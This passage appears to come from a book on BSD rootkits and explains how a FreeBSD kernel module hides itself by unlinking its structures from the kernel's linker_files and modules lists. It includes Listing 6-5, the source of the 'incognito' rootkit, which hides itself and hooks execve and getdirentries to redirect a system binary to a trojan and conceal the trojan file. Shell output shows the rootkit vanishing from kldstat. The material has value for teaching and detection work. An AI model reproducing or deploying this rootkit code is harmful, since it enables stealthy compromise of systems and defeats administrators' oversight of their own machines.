Hiding a KLD

To remedy this problem, we'll employ some DKOM to hide the rootkit, which is, technically, a KLD.

Recall from [Chapter 1](https://learning.oreilly.com/library/view/designing-bsd-rootkits/9781593271428/ch01.html) that whenever you load a KLD into the kernel, you are actually loading a linker file that contains one or more kernel modules. As a result, whenever a KLD is loaded, it is stored on two different lists: linker_files and modules. As their names imply, linker_files contains the set of loaded linker files, while modules contains the set of loaded kernel modules.

As with the previous DKOM code, the KLD hiding routine will traverse both of these lists in a safe manner and remove the structure(s) of your choosing.
The linker_files List

The linker_files list is defined in the file /sys/kern/kern_linker.c as follows:

static linker_file_list_t linker_files;

Notice that linker_files is declared as of type linker_file_list_t, which is defined in the <sys/linker.h> header as follows:

typedef TAILQ_HEAD(, linker_file) linker_file_list_t;

From these listings, you can see that linker_files is simply a doubly-linked tail queue of linker_file structures.

An interesting detail about linker_files is that it has an associated counter, which is defined in the file /sys/kern/kern_linker.c as:

static int next_file_id = 1;

When a linker file is loaded (i.e., whenever an entry is added to linker_files), its file ID number becomes the current value of next_file_id, which is then increased by one.

Another interesting detail about linker_files is that, unlike the other lists in this book, it is not protected by a dedicated lock; this forces us to make use of Giant. Giant is, more or less, the "catchall" lock designed to protect the entire kernel. It is defined in the <sys/mutex.h> header as follows:

extern struct mtx Giant;

Note

In FreeBSD 6.0, linker_files does have an associated lock, which is named kld_mtx. However, kld_mtx doesn't really protect linker_files, which is why we use Giant instead. In FreeBSD version 7, linker_files is protected by an sx lock.
The linker_file Structure

The context of each linker file is maintained in a linker_file structure, which is defined in the <sys/linker.h> header. The following list describes the fields in struct linker_file that you'll need to understand in order to hide a linker file.

int refs;

    This field maintains the linker file's reference count.

    An important point to note is that the very first linker_file structure on linker_files is the current kernel image, and whenever a linker file is loaded, this structure's refs field is increased by one, as illustrated below:

    $ kldstat
    Id Refs Address    Size     Name
     1    3 0xc0400000 63070c   kernel
     2   16 0xc0a31000 568dc    acpi.ko
    $ sudo kldload ./incognito-0.2.ko
    $ kldstat
    Id Refs Address    Size     Name
     1    4 0xc0400000 63070c   kernel
     2   16 0xc0a31000 568dc    acpi.ko
     3    1 0xc1e89000 2000     incognito-0.2.ko

    As you can see, prior to loading incognito-0.2.ko, the current kernel image's reference count is 3, but afterward, it's 4. Thus, when hiding a linker file, you have to remember to decrease the current kernel image's refs field by one.
TAILQ_ENTRY(linker_file) link;

    This field contains the linkage pointers that are associated with the linker_file structure, which is stored on the linker_files list. This field is referenced during insertion, removal, and traversal of linker_files.
char* filename;

    This field contains the linker file's name.

The modules List

The modules list is defined in the file /sys/kern/kern_module.c as follows:

static modulelist_t modules;

Notice that modules is declared as of type modulelist_t, which is defined in the file /sys/kern/kern_module.c as follows:

typedef TAILQ_HEAD(, module) modulelist_t;

From these listings, you can see that modules is simply a doubly-linked tail queue of module structures.

Like the linker_files list, modules also has an associated counter, which is defined in the file /sys/kern/kern_module.c as:

static int nextid = 1;

For every kernel module that is loaded, its modid becomes the current value of nextid, which is then increased by one.

The resource access control associated with the modules list is defined in the <sys/module.h> header as follows:

extern struct sx modules_sx;

The module Structure

The context of each kernel module is maintained in a module structure, which is defined in the file /sys/kern/kern_module.c. The following list describes the fields in struct module that you'll need to understand in order to hide a kernel module.

TAILQ_ENTRY(module) link;

    This field contains the linkage pointers that are associated with the module structure, which is stored on the modules list. This field is referenced during insertion, removal, and traversal of modules.
char* name;

    This field contains the kernel module's name.

Example

Listing 6-5 shows the new-and-improved rootkit, which can now hide itself. It works by removing its linker_file and module structure from the linker_files and modules lists. To keep things consistent, it also decrements the current kernel image's reference count, the linker files counter (next_file_id), and the modules counter (nextid) by one.
Note

To save space, I haven't relisted the execution redirection and file hiding routines.

#include <sys/types.h>
#include <sys/param.h>
#include <sys/proc.h>
#include <sys/module.h>
#include <sys/sysent.h>
#include <sys/kernel.h>
#include <sys/systm.h>
#include <sys/syscall.h>
#include <sys/sysproto.h>
#include <sys/malloc.h>

#include <sys/linker.h>
#include <sys/lock.h>
#include <sys/mutex.h>

#include <vm/vm.h>
#include <vm/vm_page.h>
#include <vm/vm_map.h>

#include <dirent.h>

#define ORIGINAL        "/sbin/hello"
#define TROJAN          "/sbin/trojan_hello"
#define T_NAME          "trojan_hello"
#define VERSION         "incognito-0.3.ko"

/*
 * The following is the list of variables you need to reference in order
 * to hide this module, which aren't defined in any header files.
 */
extern linker_file_list_t linker_files;
extern struct mtx kld_mtx;
extern int next_file_id;
typedef TAILQ_HEAD(, module) modulelist_t;
extern modulelist_t modules;
extern int nextid;
struct module {
        TAILQ_ENTRY(module)     link;    /* chain together all modules */
        TAILQ_ENTRY(module)     flink;   /* all modules in a file */
        struct linker_file      *file;   /* file which contains this module */
        int                     refs;    /* reference count */
        int                     id;      /* unique id number */
        char                    *name;   /* module name */
        modeventhand_t          handler; /* event handler */
        void                    *arg;    /* argument for handler */
        modspecific_t           data;    /* module specific data */
};

/*
 * execve system call hook.
 * Redirects the execution of ORIGINAL into TROJAN.
 */
static int
execve_hook(struct thread *td, void *syscall_args)
{
. . .
}

/*
 * getdirentries system call hook.
 * Hides the file T_NAME.
 */
static int
getdirentries_hook(struct thread *td, void *syscall_args)
{
. . .
}

/* The function called at load/unload. */
static int
load(struct module *module, int cmd, void *arg)
{
        struct linker_file *lf;
        struct module *mod;

        mtx_lock(&Giant);
        mtx_lock(&kld_mtx);

        /* Decrement the current kernel image's reference count. */
        (&linker_files)->tqh_first->refs--;

        /*
         * Iterate through the linker_files list, looking for VERSION.
         * If found, decrement next_file_id and remove from list.
         */
        TAILQ_FOREACH(lf, &linker_files, link) {
                if (strcmp(lf->filename, VERSION) == 0) {
                        next_file_id--;
                        TAILQ_REMOVE(&linker_files, lf, link);
                        break;
                }
        }

        mtx_unlock(&kld_mtx);
        mtx_unlock(&Giant);

        sx_xlock(&modules_sx);

        /*
         * Iterate through the modules list, looking for "incognito."
         * If found, decrement nextid and remove from list.
         */
        TAILQ_FOREACH(mod, &modules, link) {
                if (strcmp(mod->name, "incognito") == 0) {
                        nextid--;
                        TAILQ_REMOVE(&modules, mod, link);
                        break;
                }
        }

        sx_xunlock(&modules_sx);

        sysent[SYS_execve].sy_call = (sy_call_t *)execve_hook;
		sysent[SYS_getdirentries].sy_call = (sy_call_t *)getdirentries_hook;

        return(0);
}

static moduledata_t incognito_mod = {
        "incognito",            /* module name */
        load,                   /* event handler */
        NULL                    /* extra data */
};

DECLARE_MODULE(incognito, incognito_mod, SI_SUB_DRIVERS, SI_ORDER_MIDDLE);

Listing 6-5: incognito-0.3.c

Now, loading the above KLD gives us:

$ kldstat
Id Refs Address    Size     Name
 1    3 0xc0400000 63070c   kernel
 2   16 0xc0a31000 568dc    acpi.ko
$ sudo kldload ./incognito-0.3.ko
$ hello
May the schwartz be with you!
$ ls /sbin/t*
/sbin/tunefs
$ kldstat
Id Refs Address    Size     Name
 1    3 0xc0400000 63070c   kernel
 2   16 0xc0a31000 568dc    acpi.ko

Note how the output of kldstat(8) is the same before and after installing the rootkit—groovy!

At this point, you can redirect the execution of hello into trojan_hello while hiding both trojan_hello and the rootkit itself from the system (which, subsequently, makes it unloadable). There is just one more problem. When you install trojan_hello into /sbin/, the directory's access, modification, and change times update—a dead giveaway that something is amiss.